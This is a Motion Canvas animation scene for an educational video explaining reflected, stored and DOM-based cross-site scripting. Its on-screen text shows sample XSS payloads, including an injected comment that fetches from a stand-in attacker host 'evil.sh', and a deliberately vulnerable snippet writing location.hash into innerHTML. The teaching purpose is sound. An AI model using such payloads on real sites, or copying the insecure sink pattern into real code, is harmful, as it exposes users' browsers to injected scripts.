// Scene 03 — THE THREE SMUGGLING ROUTES: reflected (poisoned mirror),
// stored (archive vault), DOM-based (client-side lab). Wide map, then a
// glide into each chamber.
// Timing rule: every shot body consumes exactly (D[id] - 0.6) via shot().
import { Circle, Line, Node, Rect, Txt, makeScene2D } from "@motion-canvas/2d";
import {
  all,
  createRef,
  createSignal,
  easeInCubic,
  easeInOutCubic,
  easeOutBack,
  easeOutCubic,
  linear,
  waitFor,
  type ThreadGenerator,
} from "@motion-canvas/core";
import {
  Backdrop,
  CaptionRail,
  C,
  FA,
  FAX,
  MONO,
  Packet,
  Person,
  Tag,
  AttackCursor,
  cameraTravel,
} from "../components";
import {
  Browser,
  CodeEditor,
  Chip,
  DbCylinder,
  RouteChamber,
  TerminalWindow,
} from "../components";

const D: Record<string, number> = { "6": 48.81, "7": 35.78, "8": 42.03 };

const CAPS: Record<string, string> = {
  "6": "Although every XSS vulnerability exploits that same confusion between code and data, the payload can reach the victim's browser through three distinct delivery mechanisms that dictate how an attack unfolds in the real world. The first pattern is Reflected XSS, where the malicious payload lives inside an incoming HTTP request, most commonly tucked into a URL query parameter, and the server echoes that unencoded string right back into the immediate response page. Because nothing is saved on the server, a Reflected XSS attack behaves like a poisoned mirror that only fires when an attacker persuades a victim to click a specially crafted link, or visit a page that automatically submits a hidden form.",
  "7": "The second pattern is Stored XSS, which is far more dangerous because the server saves the attacker's payload inside a persistent database, such as a forum comment, a user biography, a product review, or an internal support ticket, and serves it back as part of the normal page to every visitor who loads that view. In a Stored XSS scenario, the attacker does not need to craft a suspicious link or trick anyone into clicking a lure, because simply browsing the compromised page causes the victim's browser to execute the planted code automatically.",
  "8": "The third pattern is DOM-Based XSS, which is an inside job that happens entirely inside the victim's browser, without the malicious payload ever needing to touch the server's HTML response. Here, the server delivers a clean page alongside client-side JavaScript that reads untrusted input from a browser source, such as window.location.hash, document.referrer, or window.name, and passes that data straight into a dangerous execution sink, like innerHTML, document.write, or eval, allowing the attacker to hijack the page purely through client-side data flow.",
};

export default makeScene2D(function* (view) {
  const clock = createSignal(0);
  const cap = new CaptionRail();
  const stage = createRef<Node>();

  view.add(
    <>
      <Backdrop tag="SMUGGLING ROUTES" index="03" />
      <Node ref={stage} />
      {cap}
    </>,
  );

  let lastWorlds: Node[] = [];
  function* shot(id: string, body: ThreadGenerator, world?: Node) {
    const d = D[id];
    cap.set(CAPS[id] ?? "");
    cap.opacity(0);
    clock(0);
    yield* all(
      clock(d, d, linear),
      (function* (): ThreadGenerator {
        if (CAPS[id]) yield* cap.opacity(1, 0.3);
        for (const w of lastWorlds) {
          if (w !== world) yield* w.opacity(0, 0.4);
        }
        lastWorlds = world ? [world] : [];
        yield* body;
        const spent = clock() - 0.3;
        const remain = d - 0.6 - spent;
        if (remain < -0.05) console.warn(`shot ${id} overrun ${(-remain).toFixed(2)}s`);
        if (remain > 0.02) yield* waitFor(remain);
        yield* cap.opacity(0, 0.3);
      })(),
    );
  }

  // ---------------- shot 6: wide map + the poisoned mirror ------------------
  const w6 = createRef<Node>();
  const attackerTerm = createRef<TerminalWindow>();
  const victimBrowser = createRef<Browser>();
  const chMirror = createRef<Node>();
  const chVault = createRef<Node>();
  const chLab = createRef<Node>();
  const urlPkt = createRef<Node>();
  const echoPkt = createRef<Node>();
  const mirrorFlash = createRef<Rect>();
  const reflectNotes = createRef<Node>();

  stage().add(
    <Node ref={w6} opacity={0}>
      <TerminalWindow ref={attackerTerm} x={-640} y={-190} w={470} h={260} title="attacker@box: ~" />
      <Browser ref={victimBrowser} x={640} y={-190} w={470} h={260} url="https://shop.example.com/search" />
      {/* three chambers in the middle */}
      <RouteChamber ref={chMirror} variant="mirror" label="REFLECTED" icon={FA.shuffle} x={-330} y={110} w={420} h={300} />
      <RouteChamber ref={chVault} variant="vault" label="STORED" icon={FAX.archive} x={110} y={110} w={420} h={300} />
      <RouteChamber ref={chLab} variant="lab" label="DOM-BASED" icon={FAX.flask} x={550} y={110} w={420} h={300} />
      {/* route lines from terminal into each chamber and onward are added below */}
      <Node ref={urlPkt} x={-640} y={-60} opacity={0}>
        <Packet label="GET /search?q=" sub="<script>alert(1)</script>" color={C.coral} w={430} />
      </Node>
      <Node ref={echoPkt} x={-330} y={110} opacity={0}>
        <Packet label="HTTP RESPONSE" sub="payload echoed unencoded" color={C.coral} w={430} />
      </Node>
      <Rect ref={mirrorFlash} width={420} height={300} x={-330} y={110} fill={C.mintSoft} opacity={0} />
      <Node ref={reflectNotes} x={0} y={300} opacity={0}>
        <Chip text={`${FA.bolt}  NOTHING SAVED — FIRES ONLY ON A TRUSTED CLICK`} color={C.coral} size={19} />
      </Node>
    </Node>,
  );

  // route lines, built imperatively (dashes terminal->chambers->browser)
  const routes: Line[] = [];
  const routePts: [number, number, number, number][] = [
    [-405, -60, -430, -30],
    [-405, -60, 10, -40],
    [-405, -60, 450, -40],
    [-180, 160, 405, -60],
    [260, 160, 405, -60],
    [700, 160, 405, -60],
  ];
  for (const [x1, y1, x2, y2] of routePts) {
    const line = new Line({
      points: [[x1, y1], [x2, y2]],
      stroke: C.dim,
      lineWidth: 3,
      lineDash: [10, 8],
      endArrow: true,
      arrowSize: 12,
    }) as Line;
    line.opacity(0.5);
    w6().add(line);
    routes.push(line);
  }

  // terminal output line for the crafted link
  const termLine = attackerTerm().addLine([
    { t: "$ ", c: C.dim },
    { t: "curl '", c: C.silver },
    { t: "https://shop.example.com/search?q=<script>…", c: C.coral },
    { t: "'", c: C.silver },
  ]);
  termLine.opacity(0);

  yield* shot("6", (function* (): ThreadGenerator {
    let t = 0;
    const budget = D["6"] - 0.6;

    // wide map
    yield* w6().opacity(1, 0.5, easeOutCubic);
    t += 0.5;
    yield* termLine.opacity(1, 0.3);
    t += 0.3;
    // glide toward the mirrored corridor
    yield* cameraTravel(stage(), "push", 0.8);
    t += 0.8;
    // crafted URL leaves the attacker
    yield* all(urlPkt().opacity(1, 0.25), urlPkt().position.x(-350, 0.9, easeInOutCubic));
    t += 1.15;
    yield* urlPkt().opacity(0, 0.2);
    t += 0.2;
    // bounces off the server like light off a mirror
    yield* all(mirrorFlash().opacity(0.25, 0.12), echoPkt().opacity(1, 0.15));
    t += 0.3;
    yield* mirrorFlash().opacity(0, 0.25);
    t += 0.25;
    yield* all(
      echoPkt().position.x(500, 0.9, easeInOutCubic),
      echoPkt().position.y(-100, 0.9, easeInOutCubic),
      cameraTravel(stage(), "track-right", 0.9),
    );
    t += 0.9;
    yield* echoPkt().opacity(0, 0.2);
    // ignites inside the victim's tab
    yield* all(victimBrowser().flash().opacity(0.3, 0.18), victimBrowser().scale(1.03, 0.18));
    t += 0.4;
    yield* all(victimBrowser().flash().opacity(0, 0.35), victimBrowser().scale(1, 0.3));
    t += 0.35;
    yield* all(reflectNotes().opacity(1, 0.3, easeOutCubic), cameraTravel(stage(), "pull", 0.8));
    t += 1.1;
    let idle = budget - t;
    while (idle > 0.9) {
      yield* all(mirrorFlash().opacity(0.12, 0.4, easeInOutCubic));
      yield* all(mirrorFlash().opacity(0, 0.4, easeInOutCubic));
      idle -= 0.8;
    }
  })(), w6());

  // ---------------- shot 7: the stored archive vault -------------------------
  const w7 = createRef<Node>();
  const attacker7 = createRef<Node>();
  const comment = createRef<CodeEditor>();
  const db7 = createRef<DbCylinder>();
  const victims: Node[] = [];
  const gone7 = createRef<Node>();
  const auto7 = createRef<Node>();
  const browser7 = createRef<Browser>();

  stage().add(
    <Node ref={w7} opacity={0}>
      <AttackCursor ref={attacker7} x={-660} y={-190} />
      <CodeEditor ref={comment} x={-560} y={-30} w={700} h={210} title="forum — new comment" accent={C.amber} fs={22} />
      <DbCylinder ref={db7} x={-60} y={-60} w={330} h={360} label="COMMENTS DB" accent={C.amber} />
      <Browser ref={browser7} x={620} y={-160} w={560} h={340} url="https://forum.example.com/post/42" />
      <Node ref={gone7} x={-660} y={-100} opacity={0}>
        <Chip text="ATTACKER GONE — NO LURE LINK" color={C.dim} size={18} />
      </Node>
      <Node ref={auto7} x={0} y={250} opacity={0}>
        <Chip text={`${FA.triangleExclamation}  BROWSING THE PAGE IS ENOUGH — CODE FIRES AUTOMATICALLY`} color={C.coral} size={19} />
      </Node>
    </Node>,
  );

  // three victims walk in from the right, built imperatively
  for (let i = 0; i < 3; i++) {
    const v = new Node({ x: 1050 + i * 60, y: 120, opacity: 0 });
    v.add(<Person name={`VICTIM ${i + 1}`} color={C.mintSoft} scale={0.9} />);
    w7().add(v);
    victims.push(v);
  }

  comment().setLines([
    [{ t: "Great post! Thanks.", c: C.mintSoft }],
    [{ t: "<img src=x onerror=", c: C.coral }, { t: "fetch('//evil.sh')", c: C.amber }, { t: ">", c: C.coral }],
  ]);

  yield* shot("7", (function* (): ThreadGenerator {
    let t = 0;
    const budget = D["7"] - 0.6;

    yield* w7().opacity(1, 0.45, easeOutCubic);
    t += 0.45;
    yield* cameraTravel(stage(), "push", 0.7);
    t += 0.7;
    // attacker drops the poisoned comment into the database drawer
    yield* comment().revealLines(1.0);
    t += 1.0;
    yield* all(comment().position.y(60, 0.7, easeInCubic), comment().opacity(0.25, 0.7), db7().shell().stroke(C.coral, 0));
    t += 0.7;
    yield* db7().shell().lineWidth(5, 0.25);
    t += 0.25;
    yield* all(gone7().opacity(1, 0.3), attacker7().opacity(0.25, 0.4));
    t += 0.7;
    // three separate victims walk in later and trigger it automatically
    for (let i = 0; i < victims.length; i++) {
      const v = victims[i];
      yield* all(
        v.opacity(1, 0.3, easeOutCubic),
        v.position.x(440 + i * 130, 0.8, easeInOutCubic),
        cameraTravel(stage(), i === 1 ? "track-right" : "track-left", 0.8),
      );
      t += 1.1;
      yield* all(browser7().flash().opacity(0.3, 0.15), browser7().scale(1.03, 0.15));
      t += 0.2;
      yield* all(browser7().flash().opacity(0, 0.3), browser7().scale(1, 0.25));
      t += 0.3;
      yield* v.opacity(0.55, 0.3);
      t += 0.3;
    }
    yield* all(auto7().opacity(1, 0.3, easeOutCubic), auto7().scale(1.06, 0.3, easeOutBack));
    t += 0.6;
    yield* auto7().scale(1, 0.2, easeOutCubic);
    t += 0.2;
  })(), w7());

  // ---------------- shot 8: the DOM-based laboratory -------------------------
  const w8 = createRef<Node>();
  const server8 = createRef<Node>();
  const cleanTag = createRef<Node>();
  const srcPanel = createRef<CodeEditor>();
  const sinkPanel = createRef<Node>();
  const tainted = createRef<Node>();
  const hijack = createRef<Node>();
  const srcChips: Node[] = [];
  const sinkChips: Node[] = [];

  stage().add(
    <Node ref={w8} opacity={0}>
      <Node ref={server8} x={-620} y={-190}>
        <Rect width={420} height={120} fill={C.panel} stroke={C.silver} lineWidth={2.5}>
          <Txt text={`${FA.server}  WEB SERVER`} fill={C.silver} fontFamily={MONO} fontSize={24} fontWeight={700} y={-18} />
          <Txt text="CLEAN HTML + JS BUNDLE" fill={C.mint} fontFamily={MONO} fontSize={19} y={22} />
        </Rect>
      </Node>
      <Node ref={cleanTag} x={-620} y={-100} opacity={0}>
        <Chip text={`${FA.circleCheck}  RESPONSE NEVER CONTAINS THE PAYLOAD`} color={C.mint} size={17} />
      </Node>
      {/* browser JS engine reads a source, writes a sink */}
      <CodeEditor
        ref={srcPanel}
        x={-330}
        y={40}
        w={820}
        h={300}
        title="BROWSER — app.js (client-side)"
        accent={C.mintSoft}
        fs={23}
      />
      <Node ref={sinkPanel} x={560} y={-80}>
        <Rect width={620} height={200} fill={C.panel} stroke={C.coral} lineWidth={2.5}>
          <Txt text={`${FA.bolt}  DANGEROUS SINKS`} fill={C.coral} fontFamily={MONO} fontSize={22} fontWeight={800} y={-70} />
        </Rect>
      </Node>
      <Node ref={tainted} x={-330} y={-80} opacity={0}>
        <Packet label="TAINTED INPUT" sub="location.hash = #<svg onload=…>" color={C.coral} w={520} />
      </Node>
      <Node ref={hijack} x={560} y={140} opacity={0}>
        <Chip text={`${FA.userSecret}  PAGE HIJACKED — SERVER NEVER SAW IT`} color={C.coral} size={20} />
      </Node>
    </Node>,
  );

  srcPanel().setLines([
    [{ t: "// SOURCE: untrusted browser input", c: C.dim }],
    [{ t: "const input = ", c: C.silver }, { t: "location.hash", c: C.amber }, { t: ";", c: C.silver }],
    [{ t: "// SINK: straight into the live page", c: C.dim }],
    [{ t: "results.", c: C.silver }, { t: "innerHTML", c: C.coral }, { t: " = input;", c: C.silver }],
  ]);

  // source + sink chips, built imperatively
  const srcLabels = ["location.hash", "document.referrer", "window.name"];
  const sinkLabels = ["innerHTML", "document.write", "eval()"];
  for (let i = 0; i < 3; i++) {
    const s = new Node({ x: -620, y: 160 + i * 74, opacity: 0 });
    s.add(<Chip text={srcLabels[i]} color={C.amber} size={19} />);
    w8().add(s);
    srcChips.push(s);
    const k = new Node({ x: 560, y: -30 + i * 68, opacity: 0 });
    k.add(<Chip text={sinkLabels[i]} color={C.coral} size={19} />);
    w8().add(k);
    sinkChips.push(k);
  }
  const flow = new Line({
    points: [[-120, 100], [220, 100]],
    stroke: C.coral,
    lineWidth: 5,
    endArrow: true,
    arrowSize: 16,
  }) as Line;
  flow.end(0);
  w8().add(flow);

  yield* shot("8", (function* (): ThreadGenerator {
    let t = 0;
    const budget = D["8"] - 0.6;

    yield* w8().opacity(1, 0.45, easeOutCubic);
    t += 0.45;
    yield* all(cleanTag().opacity(1, 0.3), cameraTravel(stage(), "push", 0.7));
    t += 1.0;
    // the server's part is done — it dims into the background
    yield* all(server8().opacity(0.3, 0.5), cleanTag().opacity(0.5, 0.5));
    t += 0.5;
    yield* srcPanel().box().opacity(1, 0.3);
    t += 0.3;
    yield* srcPanel().revealLines(1.2);
    t += 1.2;
    yield* cameraTravel(stage(), "track-right", 0.8);
    t += 0.8;
    // tainted text pours from the source…
    yield* tainted().opacity(1, 0.3, easeOutCubic);
    t += 0.3;
    yield* all(tainted().position.x(-20, 0.8, easeInOutCubic));
    t += 0.8;
    // …through the flow arrow…
    yield* flow.end(1, 0.45, easeInOutCubic);
    t += 0.45;
    // …into the sink chips
    for (const k of sinkChips) {
      yield* k.opacity(1, 0.25, easeOutCubic);
      t += 0.25;
    }
    yield* all(hijack().opacity(1, 0.3, easeOutCubic), hijack().scale(1.07, 0.3, easeOutBack));
    t += 0.6;
    yield* hijack().scale(1, 0.2, easeOutCubic);
    t += 0.2;
    yield* cameraTravel(stage(), "pull", 0.7);
    t += 0.7;
    let idle = budget - t;
    while (idle > 1.0) {
      yield* all(tainted().position.y(20, 0.45, easeInOutCubic));
      yield* all(tainted().position.y(0, 0.45, easeInOutCubic));
      idle -= 0.9;
    }
  })(), w8());
});
